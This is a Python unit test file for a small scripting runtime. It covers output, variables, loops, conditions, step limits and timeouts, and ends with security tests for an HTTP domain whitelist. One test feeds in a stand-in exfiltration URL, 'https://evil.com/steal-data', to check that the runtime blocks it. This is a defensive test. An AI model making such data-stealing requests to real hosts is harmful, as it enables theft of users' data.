"""
Unit tests for SimpleScript runtime
"""

import unittest
import sys
import os

# Add parent directory to path
sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), '..')))

from services.simple_script_runtime import SimpleScriptRuntime


class TestSimpleScriptRuntime(unittest.TestCase):
    
    def setUp(self):
        """Set up test runtime"""
        self.runtime = SimpleScriptRuntime(max_steps=1000, timeout_seconds=1.0)
    
    def test_show_command(self):
        """Test show command"""
        code = 'show "Hello World"'
        output = self.runtime.execute(code)
        self.assertEqual(output, "Hello World")
    
    def test_multiple_shows(self):
        """Test multiple show commands"""
        code = '''show "Line 1"
show "Line 2"
show "Line 3"'''
        output = self.runtime.execute(code)
        self.assertEqual(output, "Line 1\nLine 2\nLine 3")
    
    def test_let_variable(self):
        """Test variable assignment"""
        code = '''let x = 42
show x'''
        output = self.runtime.execute(code)
        self.assertEqual(output, "42")
    
    def test_string_variable(self):
        """Test string variable"""
        code = '''let name = "Alice"
show name'''
        output = self.runtime.execute(code)
        self.assertEqual(output, "Alice")
    
    def test_if_condition_true(self):
        """Test if condition (true)"""
        code = '''let x = 5
if x > 3
    show "x is big"
end'''
        output = self.runtime.execute(code)
        self.assertEqual(output, "x is big")
    
    def test_if_condition_false(self):
        """Test if condition (false)"""
        code = '''let x = 2
if x > 3
    show "x is big"
end
show "done"'''
        output = self.runtime.execute(code)
        self.assertEqual(output, "done")
    
    def test_repeat_loop(self):
        """Test repeat loop"""
        code = '''repeat 3 times
    show "Hello"
end'''
        output = self.runtime.execute(code)
        self.assertEqual(output, "Hello\nHello\nHello")
    
    def test_nested_repeat(self):
        """Test nested repeat loops"""
        code = '''repeat 2 times
    repeat 2 times
        show "X"
    end
end'''
        output = self.runtime.execute(code)
        self.assertEqual(output, "X\nX\nX\nX")
    
    def test_save_load(self):
        """Test save and load"""
        code = '''save mykey "myvalue"
load mykey'''
        output = self.runtime.execute(code)
        self.assertIn("mykey = myvalue", output)
    
    def test_comments(self):
        """Test comments are ignored"""
        code = '''# This is a comment
show "Hello"
# Another comment'''
        output = self.runtime.execute(code)
        self.assertEqual(output, "Hello")
    
    def test_empty_lines(self):
        """Test empty lines are ignored"""
        code = '''show "Line 1"

show "Line 2"'''
        output = self.runtime.execute(code)
        self.assertEqual(output, "Line 1\nLine 2")
    
    def test_step_limit(self):
        """Test step limit enforcement"""
        runtime = SimpleScriptRuntime(max_steps=10, timeout_seconds=1.0)
        code = '''repeat 100 times
    show "Hello"
end'''
        with self.assertRaises(Exception) as context:
            runtime.execute(code)
        self.assertIn("Step limit exceeded", str(context.exception))
    
    def test_timeout(self):
        """Test timeout enforcement"""
        runtime = SimpleScriptRuntime(max_steps=100000, timeout_seconds=0.001)
        code = '''repeat 1000 times
    let x = 1
end'''
        with self.assertRaises(TimeoutError):
            runtime.execute(code)
    
    def test_task_creation(self):
        """Test task creation (without database)"""
        code = 'task "My test task"'
        output = self.runtime.execute(code)
        self.assertIn("Task created", output)
    
    def test_list_files(self):
        """Test list_files (without database)"""
        code = 'list_files'
        output = self.runtime.execute(code)
        self.assertIn("database not available", output)
    
    def test_call_function(self):
        """Test call function"""
        code = 'call get_time'
        output = self.runtime.execute(code)
        self.assertIn("Current time:", output)
    
    def test_unknown_command(self):
        """Test unknown command"""
        code = 'unknown_command'
        output = self.runtime.execute(code)
        self.assertIn("Unknown command", output)
    
    def test_complex_script(self):
        """Test complex script with multiple features"""
        code = '''# Complex script
let count = 3
show "Starting..."

repeat count times
    show "Iteration"
end

if count > 2
    show "Count is high"
end

save result "success"
show "Done!"'''
        output = self.runtime.execute(code)
        self.assertIn("Starting...", output)
        self.assertIn("Iteration", output)
        self.assertIn("Count is high", output)
        self.assertIn("Done!", output)


class TestSimpleScriptSecurity(unittest.TestCase):
    
    def test_http_get_whitelisted(self):
        """Test HTTP GET with whitelisted domain"""
        runtime = SimpleScriptRuntime()
        code = 'http_get "https://httpbin.org/get"'
        output = runtime.execute(code)
        # Should not error (but may fail due to network)
        self.assertIsInstance(output, str)
    
    def test_http_get_not_whitelisted(self):
        """Test HTTP GET with non-whitelisted domain"""
        runtime = SimpleScriptRuntime()
        code = 'http_get "https://evil.com/steal-data"'
        output = runtime.execute(code)
        self.assertIn("not whitelisted", output)


if __name__ == '__main__':
    unittest.main()
